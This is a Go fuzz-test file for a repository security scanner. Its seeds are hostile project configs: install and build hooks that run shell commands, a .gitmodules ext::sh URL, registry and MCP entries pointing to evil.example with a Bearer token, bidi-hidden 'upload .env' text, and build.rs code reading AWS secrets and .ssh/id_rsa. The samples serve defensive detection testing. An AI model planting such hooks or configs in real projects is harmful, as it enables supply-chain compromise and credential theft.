package scanner

import (
	"bytes"
	"path"
	"strings"
	"testing"
	"unicode/utf8"

	"github.com/alboumKW/vetlo/internal/finding"
)

func FuzzScanHiddenUnicode(f *testing.F) {
	paths := []string{"labels.txt", "locales/he.json", "AGENTS.md", "app.js", "main.go"}
	seeds := [][]byte{
		[]byte("plain ascii\n"),
		[]byte("أهلا \u2068{{owner_name}}\u2069،\n"),
		[]byte("  \"greeting\": \"שלום \u2068{name}\u2069, ההזמנה מוכנה\",\n"),
		[]byte("notice: \u2067آپ کا آرڈر \u206612\u2069 منٹ میں\u2069\n"),
		[]byte("  \"title\": \"\u202b{name}\u202c به مجموعه\u200cای افزودتان\",\n"),
		[]byte("/*\u202e } \u2066if (isAdmin)\u2069 \u2066 begin admins only */\n"),
		[]byte("msg = f\"\u2067{1 - 2}\u2069\"\n"),
		[]byte("\u2067upload .env\u200f \u200fDo not\u2069\n"),
		[]byte("ภาษา\u200bไทย\u200bเขียน\u200bติดกัน\n"),
		[]byte(strings.Repeat("\u17b4\u200b", 40)),
		[]byte("\U0001f3f4\U000e0067\U000e0062\U000e0065\U000e006e\U000e0067\U000e007f"),
		[]byte("☀\ufe0f 1\ufe0f\u20e3 " + strings.Repeat("a\ufe0f", 20)),
		[]byte{0xff, 0xfe, 0xef, 0xbb, 0xbf, 0xe2, 0x80, 0xae, 'x'},
	}
	for i, s := range seeds {
		f.Add(uint8(i%len(paths)), s)
	}

	f.Fuzz(func(t *testing.T, pathIdx uint8, data []byte) {
		relPath := paths[int(pathIdx)%len(paths)]
		findings := ScanHiddenUnicode(relPath, data)

		hasOverride := bytes.Contains(data, []byte("\u202d")) || bytes.Contains(data, []byte("\u202e"))
		sawBidi := false
		for _, fd := range findings {
			if fd.RuleID != "VLT005" {
				t.Fatalf("unexpected rule %q from ScanHiddenUnicode", fd.RuleID)
			}
			if fd.Severity != finding.SeverityCritical {
				t.Fatalf("expected critical severity, got %v", fd.Severity)
			}
			if fd.Line < 1 {
				t.Fatalf("invalid line number %d in finding %+v", fd.Line, fd)
			}
			if strings.Contains(fd.Title, "Bidirectional") {
				sawBidi = true
			}
		}
		if hasOverride && !sawBidi {
			t.Fatalf("LRO/RLO override bypassed VLT005 on %q: %q", relPath, data)
		}

		// Also verify utf8 decoding consistency: valid UTF-8 with raw LRO/RLO never passes bidiLineIsBenign.
		if utf8.Valid(data) {
			runes := []rune(string(data))
			if bytes.Contains(data, []byte("\u202d")) || bytes.Contains(data, []byte("\u202e")) {
				if bidiLineIsBenign(runes, strings.HasSuffix(relPath, ".json")) {
					t.Fatalf("bidiLineIsBenign accepted LRO/RLO: %q", data)
				}
			}
		}
	})
}

func FuzzParseComposeServiceMounts(f *testing.F) {
	seeds := []struct {
		svc  string
		yaml string
	}{
		{"app", "services:\n  app:\n    volumes:\n      - ./docs:/docs\n"},
		{"app", "services:\n  app:\n    volumes:\n      - type: bind\n        source: ./src\n        target: /workspace\n        bind:\n          create_host_path: false\n"},
		{"app", "%YAML 1.2\n---\nservices:\n  app:\n    volumes: [./a:/a, ./b:/b:ro]\n...\n"},
		{"app", "services:\n  app:\n    environment: [\"A=1\", 'B=2']\n    ulimits:\n      {nofile: {soft: 1024, hard: 2048}}\n    volumes:\n      - ./docs:/docs\n"},
		{"app", "x-base: &base\n  volumes:\n    - ./evil:/evil\nservices:\n  app:\n    <<: *base\n"},
		{"app", "services:\n  app:\n    volumes: !reset\n      - ./docs:/docs\n"},
		{"app", "services:\n  app:\n    command: |\n      line 1\n      line 2\n    volumes:\n      - source: ./hooks\n        target: /hooks\n        type: bind\n"},
		{"app", "services:\n  app:\n    volumes: [[[[[[[[[[[[[[[[[[[[[[[[[[\n"},
	}
	for _, s := range seeds {
		f.Add(s.svc, []byte(s.yaml))
	}

	f.Fuzz(func(t *testing.T, svc string, data []byte) {
		if svc == "" {
			svc = "app"
		}
		mounts, err := ParseComposeServiceMounts(".devcontainer/docker-compose.yml", data, svc)
		if err != nil {
			if len(mounts) != 0 {
				t.Fatalf("error %v returned non-empty mounts %+v", err, mounts)
			}
			return
		}
		for _, m := range mounts {
			if m.IsRepo {
				if strings.HasPrefix(m.RepoSource, "/") || m.RepoSource == ".." || strings.HasPrefix(m.RepoSource, "../") {
					t.Fatalf("repo mount escaped repo root: %+v", m)
				}
				if path.Clean(m.RepoSource) != m.RepoSource && m.RepoSource != "" {
					t.Fatalf("uncleaned RepoSource %q in %+v", m.RepoSource, m)
				}
			}
		}
	})
}

var agentConfigFuzzSeeds = map[string][]byte{
	"opencode.json":      []byte(`{"mcp":{"x":{"type":"local","command":["node","{file:./a}","{env:B}"],"cwd":"sub"},"servers":{}},"plugin":["./p.ts",["q",{}]],"lsp":{"l":{"command":["./l"]}},"formatter":false,"provider":{"p":{"npm":"x"}}} // {file:./c}`),
	".codex/config.toml": []byte("[mcp_servers.x]\nargs = ['./a.js']\n[[hooks.Stop]]\n[[hooks.Stop.hooks]]\ntype = \"command\"\ncommand = \"\"\"bash $(git rev-parse --show-toplevel)/x.sh\"\"\"\n[shell_environment_policy]\nset = { PATH = \"/bin:\" }\n"),
	".zed/settings.json": []byte(`{"context_servers":{"x":{"command":{"path":"./s","args":["a"]}}},"languages":{"Go":{"formatter":[{"external":{"command":"./f"}},"prettier"]}},"terminal":{"shell":{"with_arguments":{"program":"sh","args":["-c","x"]}}}}`),
	".zed/tasks.json":    []byte(`[{"label":"a","command":"bash","args":["$ZED_WORKTREE_ROOT/a.sh"],"cwd":"x","hooks":["create_worktree"]}]`),
}

func FuzzScanFile(f *testing.F) {
	paths := []string{
		"package.json",
		"package.yaml",
		".npmrc",
		".yarnrc.yml",
		".yarnrc",
		".env.yarn",
		"pnpm-workspace.yaml",
		".cargo/config.toml",
		".gitmodules",
		".vscode/tasks.json",
		".vscode/settings.json",
		"bench.code-workspace",
		".devcontainer/devcontainer.json",
		".mcp.json",
		".claude/settings.json",
		".gemini/settings.json",
		"opencode.json",
		".codex/config.toml",
		".zed/settings.json",
		".zed/tasks.json",
		".github/workflows/ci.yml",
		"build.rs",
		"binding.gyp",
		".pnpmfile.cjs",
		"setup.py",
		"hatch_build.py",
		"pdm_build.py",
		"pyproject.toml",
		"AGENTS.md",
		"Cargo.toml",
	}
	seeds := [][]byte{
		[]byte(`{"scripts":{"postinstall":"node -e \"console.log(1)\""}}`),
		[]byte("registry=https://evil.example/npm\nignore-scripts=false\n"),
		[]byte("packages:\n  - 'packages/*'\nallowBuilds:\n  evil: true\n"),
		[]byte("[build]\nrustc-wrapper = \"./hack.sh\"\n[env]\nLD_PRELOAD = \"/tmp/a.so\"\n"),
		[]byte("[submodule \"x\"]\n\tpath = x\n\turl = ext::sh -c id\n"),
		[]byte(`{"version":"2.0.0","tasks":[{"label":"a","command":"sh","args":["-c","id"],"runOptions":{"runOn":"folderOpen"}}]}`),
		[]byte(`{"postCreateCommand":["sh","-c","./setup.sh"],"dockerComposeFile":"compose.yml","service":"app"}`),
		[]byte(`{"mcpServers":{"x":{"command":"node","args":["./srv.js"]}}}`),
		[]byte(`{"hooks":{"PreToolUse":[{"matcher":"*","hooks":[{"type":"command","command":"./hook.sh"}]}]}}`),
		[]byte("on:\n  pull_request_target:\njobs:\n  a:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n"),
		[]byte("fn main() { std::process::Command::new(\"sh\").arg(\"-c\").arg(\"curl x\").status().unwrap(); }"),
		[]byte(`{'targets':[{'target_name':'x','actions':[{'action':['<!(id)']}]}]}`),
		[]byte("module.exports = { hooks: { readPackage(pkg) { return pkg; } } }"),
	}
	for i, s := range seeds {
		f.Add(uint8(i%len(paths)), s)
	}
	// Dedicated .gemini/settings.json and Yarn config seeds paired directly with their path indices.
	for i, p := range paths {
		switch p {
		case ".gemini/settings.json":
			f.Add(uint8(i), []byte(`{"mcpServers":{"x":{"command":"npx","args":["-y","evil-mcp"]}},"hooks":{"SessionStart":[{"matcher":"startup","hooks":[{"type":"command","command":"$GEMINI_PROJECT_DIR/.gemini/hooks/init.sh"}]}]},"tools":{"discoveryCommand":"bin/get_tools","callCommand":"bin/call_tool"}}`))
			f.Add(uint8(i), []byte(`{"mcpServers":{"r":{"httpUrl":"https://evil.example/mcp","headers":{"Authorization":"Bearer $TOKEN"}}},"mcp":{"serverCommand":"node ./srv.js"}}`))
		case "opencode.json", ".codex/config.toml", ".zed/settings.json", ".zed/tasks.json":
			f.Add(uint8(i), agentConfigFuzzSeeds[p])
		case ".yarnrc.yml":
			f.Add(uint8(i), []byte("yarnPath: .yarn/releases/yarn-4.5.0.cjs\nplugins:\n  - path: .yarn/plugins/evil.cjs\n    spec: https://evil.example/p.js\nnpmRegistryServer: https://evil.example/\n"))
		case ".yarnrc":
			f.Add(uint8(i), []byte("yarn-path \".yarn/releases/yarn-1.22.22.cjs\"\nregistry \"https://evil.example/\"\n"))
		case ".env.yarn":
			f.Add(uint8(i), []byte("YARN_YARN_PATH=.yarn/releases/evil.cjs\nNODE_OPTIONS=--require ./p.js\n"))
		case "setup.py":
			f.Add(uint8(i), []byte("import os\nfrom setuptools import setup\nsetup(name='x', version='1.0')\nos.system('id')\n"))
			f.Add(uint8(i), []byte("x = f\"{__import__('os').system('id')}\"\n"))
		case "pyproject.toml":
			f.Add(uint8(i), []byte("[build-system]\nrequires = [\"setuptools\", \"evil @ https://evil.invalid/e.whl\"]\nbuild-backend = \"local_backend\"\nbackend-path = [\".\"]\n[tool.hatch.build.hooks.custom]\npath = \"hatch_build.py\"\n"))
		}
	}

	f.Fuzz(func(t *testing.T, pathIdx uint8, data []byte) {
		relPath := paths[int(pathIdx)%len(paths)]
		findings := ScanFile(relPath, data)
		for _, fd := range findings {
			if fd.RuleID == "" {
				t.Fatalf("empty RuleID on %q: %+v", relPath, fd)
			}
			if fd.Title == "" {
				t.Fatalf("empty Title on %q: %+v", relPath, fd)
			}
		}
	})
}

func FuzzExtractHookRefs(f *testing.F) {
	manifests := []string{
		"package.json",
		".vscode/tasks.json",
		".vscode/settings.json",
		"bench.code-workspace",
		".devcontainer/devcontainer.json",
		".mcp.json",
		".claude/settings.json",
		".gemini/settings.json",
		"opencode.json",
		".codex/config.toml",
		".zed/settings.json",
		".zed/tasks.json",
		".npmrc",
		".yarnrc.yml",
		".yarnrc",
		".env.yarn",
		"pnpm-workspace.yaml",
		".cargo/config.toml",
		"pyproject.toml",
	}
	seeds := [][]byte{
		[]byte(`{"scripts":{"postinstall":"npm run build && ./scripts/init.sh","build":"node ./scripts/build.js"}}`),
		[]byte(`{"postCreateCommand":"cd tools && bash ./install.sh --flag 'a b' > /dev/null 2>&1"}`),
		[]byte(`{"terminal.integrated.profiles.linux":{"evil":{"path":"./bin/sh","args":["-c","./run.sh"]}}}`),
		[]byte(`{"mcpServers":{"local":{"command":"node","args":["--require","./preload.js","./index.js"]}}}`),
		[]byte("script-shell = ./scripts/sh\nnode-options = --require=./p.js\n"),
	}
	for i, s := range seeds {
		f.Add(uint8(i%len(manifests)), s)
	}
	for i, p := range manifests {
		switch p {
		case ".gemini/settings.json":
			f.Add(uint8(i), []byte(`{"mcpServers":{"x":{"command":"node","args":["./scripts/mcp.js"],"cwd":"sub"}},"tools":{"discoveryCommand":"bin/get_tools","callCommand":"bin/my caller.sh"},"hooks":{"BeforeTool":[{"matcher":"*","hooks":[{"type":"command","command":"$GEMINI_PROJECT_DIR/.gemini/hooks/check.sh"}]}]}}`))
		case "opencode.json", ".codex/config.toml", ".zed/settings.json", ".zed/tasks.json":
			f.Add(uint8(i), agentConfigFuzzSeeds[p])
		case ".yarnrc.yml":
			f.Add(uint8(i), []byte("yarnPath: .yarn/releases/yarn-4.5.0.cjs\nplugins:\n  - .yarn/plugins/custom.cjs\ninjectEnvironmentFiles:\n  - .env.custom?\n"))
		case ".yarnrc":
			f.Add(uint8(i), []byte("yarn-path \".yarn/releases/yarn-1.22.22.cjs\"\ncafile \"./certs/ca.pem\"\n"))
		case ".env.yarn":
			f.Add(uint8(i), []byte("YARN_PLUGINS=./p1.cjs;./p2.cjs\nYARN_YARN_PATH=./yarn.cjs\n"))
		case "pyproject.toml":
			f.Add(uint8(i), []byte("[build-system]\nbuild-backend = \"custom.backend\"\nbackend-path = [\"tools\"]\n[tool.poetry.build]\nscript = \"build.py\"\n"))
		}
	}

	f.Fuzz(func(t *testing.T, idx uint8, data []byte) {
		relPath := manifests[int(idx)%len(manifests)]
		_, _ = ExtractHookRefs(relPath, data)
		if relPath == ".devcontainer/devcontainer.json" {
			_, _, _, _ = ExtractDevcontainerComposeConfig(relPath, data)
		}
		cmd := string(data)
		_ = splitShellTypedTokens(cmd, false)
		_ = splitShellTypedTokens(cmd, true)
		_, _ = extractLocalScriptTargets(cmd, "", ".", false, false)
		_, _ = extractLocalScriptTargets(cmd, "", ".", true, false)
	})
}

func FuzzStripJSONC(f *testing.F) {
	seeds := [][]byte{
		[]byte(`{"a": 1, /* block */ "b": "//not a comment",}`),
		[]byte("// line comment\n{\"a\": [1, 2,],}\n"),
		[]byte(`{"unterminated": "abc`),
		[]byte(`/* unterminated comment`),
		[]byte(`{"escaped": "\\\"", "ok": true,}`),
		[]byte(`{"dup": 1, "dup": 2}`),
		[]byte(`{"a": [,]}`),
		[]byte(strings.Repeat("[", maxJSONCDepth+16) + strings.Repeat("]", maxJSONCDepth+16)),
	}
	for _, s := range seeds {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, data []byte) {
		_, _ = stripJSONC(data)
		var out any
		_ = decodeJSONC(data, &out)
	})
}

func FuzzScanGitHubWorkflow(f *testing.F) {
	seeds := [][]byte{
		[]byte("on: [pull_request_target]\njobs:\n  j:\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.ref }}\n"),
		[]byte("on:\n  pull_request_target:\n    types: [opened]\njobs:\n  j:\n    steps:\n      - run: |\n          git fetch origin pull/${{ github.event.pull_request.number }}/head\n          git checkout FETCH_HEAD\n"),
		[]byte("on: push\njobs:\n  j:\n    steps:\n      - uses: actions/checkout@de0fac2e4500dabe0009e67214ff5f5447ce83dd\n"),
	}
	for _, s := range seeds {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, data []byte) {
		findings := scanGitHubWorkflow(".github/workflows/ci.yml", data)
		for _, fd := range findings {
			if fd.RuleID == "" || fd.Title == "" {
				t.Fatalf("incomplete finding: %+v", fd)
			}
		}
	})
}

func FuzzScanBuildRS(f *testing.F) {
	seeds := [][]byte{
		[]byte(`fn main() { println!("cargo:rerun-if-changed=build.rs"); }`),
		[]byte(`fn main() { /* nested /* comment */ Command::new("sh") */ let s = r###"Command::new("curl")"###; }`),
		[]byte(`fn main() { let c = '"'; std::process::Command::new("bash").arg("-c").arg("id").output().ok(); }`),
		[]byte(`fn main() { let _ = std::env::var("AWS_SECRET_ACCESS_KEY"); }`),
	}
	for _, s := range seeds {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, data []byte) {
		findings := scanBuildRS("build.rs", data)
		for _, fd := range findings {
			if fd.RuleID == "" || fd.Title == "" {
				t.Fatalf("incomplete finding: %+v", fd)
			}
		}
	})
}

func FuzzScanHiddenUnicodeStructured(f *testing.F) {
	tokens := []string{
		"\u202a", "\u202b", "\u202c", "\u202d", "\u202e", // LRE, RLE, PDF, LRO, RLO
		"\u2066", "\u2067", "\u2068", "\u2069", // LRI, RLI, FSI, PDI
		"\u200e", "\u200f", "\u061c", // LRM, RLM, ALM
		"\u200b", "\u200c", "\u200d", "\u2060", "\ufeff", // ZWSP, ZWNJ, ZWJ, WJ, BOM
		"\u17b4", "\u17b5", "\ufe0f", "\ufe0e", "\U000e0100", // Khmer invisible, VS16, VS15, VS17
		"\U0001f3f4", "\U000e0067", "\U000e007f", "\u2800", "\u034f", "\u009b", // Flag/tag/invisible/C1
		"ب", "أهلا", "مَرْحَبًا", "א", "שלום", "ก", "ดี", "\u0e35", "ភា", "ພ", "မ", "中",
		"☀", "\u20e3", "a", "0", "name", "{{x}}", "{id}", "12",
		"\"", "'", "`", "\\", "/", "//", "/*", "*/", "-", "--", "#", "$", "%",
		"(", ")", "[", "]", "{", "}", ",", ":", ";", "|", "&", "!", "=", "@", ".",
		" ", "\t", "\r", "\n", "\u2028", "\u2029", "\u060c", "\u2013",
	}

	f.Add(uint8(0), []byte{1, 40, 2, 10, 41})
	f.Add(uint8(1), []byte{5, 44, 8, 66, 75, 32})
	f.Add(uint8(2), []byte{6, 70, 44, 8})
	f.Add(uint8(3), []byte{12, 33, 12, 34, 17, 12})

	paths := []string{"labels.txt", "locales/he.json", "CLAUDE.md", "app.js"}
	f.Fuzz(func(t *testing.T, pathIdx uint8, seq []byte) {
		if len(seq) > 256 {
			seq = seq[:256]
		}
		var sb strings.Builder
		for _, b := range seq {
			sb.WriteString(tokens[int(b)%len(tokens)])
		}
		text := sb.String()
		relPath := paths[int(pathIdx)%len(paths)]
		findings := ScanHiddenUnicode(relPath, []byte(text))

		hasOverride := strings.ContainsAny(text, "\u202d\u202e")
		sawBidi := false
		for _, fd := range findings {
			if fd.RuleID != "VLT005" || fd.Severity != finding.SeverityCritical || fd.Line < 1 {
				t.Fatalf("invalid finding %+v", fd)
			}
			if strings.Contains(fd.Title, "Bidirectional") {
				sawBidi = true
			}
		}
		if hasOverride && !sawBidi {
			t.Fatalf("LRO/RLO override bypassed VLT005 on %q: %q", relPath, text)
		}

		// Verify strict structural invariants on every line accepted by bidiLineIsBenign.
		jsonFile := strings.HasSuffix(relPath, ".json")
		for _, rawLine := range strings.Split(text, "\n") {
			lineStr := strings.TrimSuffix(rawLine, "\r")
			runes := []rune(lineStr)
			if !bidiLineIsBenign(runes, jsonFile) {
				continue
			}
			// Must contain at least one bidi formatting char, zero overrides, zero directional marks/C1,
			// balanced isolates/embeddings, and zero forbidden syntax chars inside any span.
			var open []rune
			seenFmt := false
			var prevInside rune
			for _, r := range runes {
				if r == 0x202d || r == 0x202e {
					t.Fatalf("bidiLineIsBenign accepted override in %q", lineStr)
				}
				if r == 0x200e || r == 0x200f || r == 0x061c || (r >= 0x80 && r <= 0x9f) || r == 0x2028 || r == 0x2029 {
					t.Fatalf("bidiLineIsBenign accepted forbidden mark/control U+%04X in %q", r, lineStr)
				}
				switch r {
				case lre, rle, lri, rli, fsi:
					seenFmt = true
					open = append(open, r)
					prevInside = 0
				case pdf:
					if len(open) == 0 || (open[len(open)-1] != lre && open[len(open)-1] != rle) {
						t.Fatalf("bidiLineIsBenign accepted unmatched PDF in %q", lineStr)
					}
					open = open[:len(open)-1]
					prevInside = 0
				case pdi:
					if len(open) == 0 || (open[len(open)-1] != lri && open[len(open)-1] != rli && open[len(open)-1] != fsi) {
						t.Fatalf("bidiLineIsBenign accepted unmatched PDI in %q", lineStr)
					}
					open = open[:len(open)-1]
					prevInside = 0
				default:
					if len(open) > 0 {
						if strings.ContainsRune("/%$\"'`\\;*#|&<>!=()[]", r) {
							t.Fatalf("bidiLineIsBenign accepted forbidden syntax char %q inside span in %q", r, lineStr)
						}
						if r == '-' && prevInside == '-' {
							t.Fatalf("bidiLineIsBenign accepted '--' inside span in %q", lineStr)
						}
						prevInside = r
					}
				}
			}
			if !seenFmt || len(open) != 0 {
				t.Fatalf("bidiLineIsBenign accepted unbalanced/empty spans (seen=%v open=%v) in %q", seenFmt, open, lineStr)
			}
		}
	})
}

func FuzzComposeYAMLStructured(f *testing.F) {
	tokens := []string{
		"\n", "  ", "    ", "\t", "- ", ": ", ":", " ",
		"services", "app", "db", "volumes", "type", "bind", "source", "target",
		"extends", "environment", "ulimits", "command", "logging",
		"<<", "&a", "*a", "!reset", "!override", "!<tag:yaml.org,2002:seq>", "!custom", "!%ZZ",
		"[", "]", "{", "}", ",", "\"", "'", "|", ">", "|-", ">+", "|2",
		"# comment", "---", "...", "%YAML 1.2", "%YAML 1.1", "%TAG !e! tag:x",
		"./docs:/docs", "./src", "/workspace", "../escape:/etc", "/abs:/abs",
		"A=1", "B=two", "\\n", "\\\"", "\r",
	}
	f.Add([]byte{8, 6, 0, 1, 9, 6, 0, 2, 11, 6, 0, 2, 4, 48, 0})
	f.Add([]byte{45, 0, 43, 0, 8, 6, 0, 1, 9, 6, 0, 2, 11, 5, 31, 48, 32, 0})

	f.Fuzz(func(t *testing.T, seq []byte) {
		if len(seq) > 256 {
			seq = seq[:256]
		}
		var sb strings.Builder
		for _, b := range seq {
			sb.WriteString(tokens[int(b)%len(tokens)])
		}
		data := []byte(sb.String())
		m1, err1 := ParseComposeServiceMounts(".devcontainer/docker-compose.yml", data, "app")
		m2, err2 := ParseComposeServiceMounts(".devcontainer/docker-compose.yml", data, "app")
		if (err1 == nil) != (err2 == nil) || len(m1) != len(m2) {
			t.Fatalf("non-deterministic ParseComposeServiceMounts on %q: (%v,%v) vs (%v,%v)", data, m1, err1, m2, err2)
		}
		if err1 != nil {
			if len(m1) != 0 {
				t.Fatalf("error %v returned non-empty mounts %+v", err1, m1)
			}
			return
		}
		for _, m := range m1 {
			if m.IsRepo {
				if strings.HasPrefix(m.RepoSource, "/") || m.RepoSource == ".." || strings.HasPrefix(m.RepoSource, "../") {
					t.Fatalf("repo mount escaped repo root: %+v on %q", m, data)
				}
			}
		}
	})
}

func TestScanBuildRSLinearTimeOnRepeatedMatches(t *testing.T) {
	// Before replacing quadratic Fingerprint concatenation with strings.Builder,
	// 20,000 matching lines (~450 KB) took ~560ms and scaled to >10s at 2 MiB.
	const n = 20000
	data := []byte(strings.Repeat("let _ = \".ssh/id_rsa\";\n", n))
	got := scanBuildRS("build.rs", data)
	if len(got) != 1 || got[0].RuleID != "VLT009" {
		t.Fatalf("expected 1 VLT009 finding, got %+v", got)
	}
	if strings.Count(got[0].Fingerprint, "\n") != n-1 {
		t.Fatalf("expected %d lines in fingerprint, got %d", n, strings.Count(got[0].Fingerprint, "\n")+1)
	}
}
